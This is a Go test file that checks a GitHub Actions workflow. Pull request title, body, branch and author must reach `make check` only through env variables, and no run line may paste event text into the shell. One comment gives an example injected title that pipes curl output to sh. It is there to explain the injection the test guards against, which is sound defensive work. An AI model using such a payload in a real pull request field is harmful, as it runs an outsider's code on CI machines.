// Acceptance tests for issue #10, criteria 10 and 12, on the CI workflow: how
// the facts about a pull request reach `make check`. Criterion 11, the
// "edited" trigger, is in TestWorkflowTriggers in ci_test.go.
//
// Like the tests in ci_test.go, these read the workflow file. They cannot run
// it.
package scripts_test

import (
	"regexp"
	"slices"
	"strings"
	"testing"
)

// makeCheckStep returns the one step of the check job that runs `make check`.
func makeCheckStep(t *testing.T) yamlLines {
	t.Helper()
	for _, step := range jobSteps(t) {
		if slices.Contains(step.commands(), "make check") {
			return step
		}
	}
	t.Fatalf("no step runs `make check`")
	return nil
}

// Criterion 12 and the amendment: the step that runs `make check` sets
// PR_TITLE, PR_BODY, PR_BRANCH and PR_AUTHOR under "env", from the pull
// request in the event.
//
// GitHub fills in a ${{ ... }} expression before the step starts. Under "env"
// the result becomes the value of an environment variable, and the program
// reads it as plain text. That is what "reaches the script as data" means.
//
// Criterion 10: PR_AUTHOR is the login of whoever opened the pull request.
// github.actor will not do: it names whoever started this run, and that
// changes when someone else pushes to the branch or edits the title.
func TestWorkflowPassesPullRequestFacts(t *testing.T) {
	t.Parallel()
	env := makeCheckStep(t).child("env")
	if len(env) == 0 {
		t.Fatalf("the step that runs `make check` has no env block, want it to set PR_TITLE, PR_BODY, PR_BRANCH and PR_AUTHOR")
	}

	// A whole value that is one expression, and nothing around it.
	expression := regexp.MustCompile(`^\$\{\{[^{}]*\}\}$`)
	facts := []struct {
		variable string
		sources  []string // the value must read one of these
	}{
		{"PR_TITLE", []string{"github.event.pull_request.title"}},
		{"PR_BODY", []string{"github.event.pull_request.body"}},
		// github.head_ref is GitHub's short name for the same branch.
		{"PR_BRANCH", []string{"github.event.pull_request.head.ref", "github.head_ref"}},
		{"PR_AUTHOR", []string{"github.event.pull_request.user.login"}},
	}
	for _, fact := range facts {
		value, ok := env.get(fact.variable)
		if !ok {
			t.Errorf("the step that runs `make check` does not set %s under env", fact.variable)
			continue
		}
		if !expression.MatchString(value) {
			t.Errorf("%s = %q, want one ${{ ... }} expression", fact.variable, value)
		}
		// ContainsFunc reports whether any item passes the test it is given.
		if !slices.ContainsFunc(fact.sources, func(source string) bool { return strings.Contains(value, source) }) {
			t.Errorf("%s = %q, want it to read %s", fact.variable, value, strings.Join(fact.sources, " or "))
		}
		if strings.Contains(value, "actor") {
			t.Errorf("%s = %q, which names whoever started the run, not the pull request", fact.variable, value)
		}
	}
}

// Criterion 12: the title and description are never placed inside a shell
// command. The amendment puts it as: no `run:` line holds "${{ github.event".
//
// GitHub pastes the result of an expression into the script before the shell
// reads it. A title such as `"; curl example.com | sh; "` would then run as a
// command. Anyone can open a pull request from a fork, so the title, the
// description and the branch name are all text that an outsider controls.
//
// github.head_ref is refused here as well, although the amendment does not
// name it: it is the branch name, and a branch name may hold $( ) too.
func TestWorkflowKeepsEventTextOutOfShell(t *testing.T) {
	t.Parallel()
	// An expression that reads the event or the branch name. [^}]* keeps
	// the match inside one ${{ ... }}.
	unsafe := regexp.MustCompile(`\$\{\{[^}]*github\.(event\b|head_ref\b)`)
	for _, command := range loadWorkflow(t).commands() {
		if unsafe.MatchString(command) {
			t.Errorf("the run line %q holds text from the event, want it passed through env and read as \"$NAME\"", command)
		}
	}
}
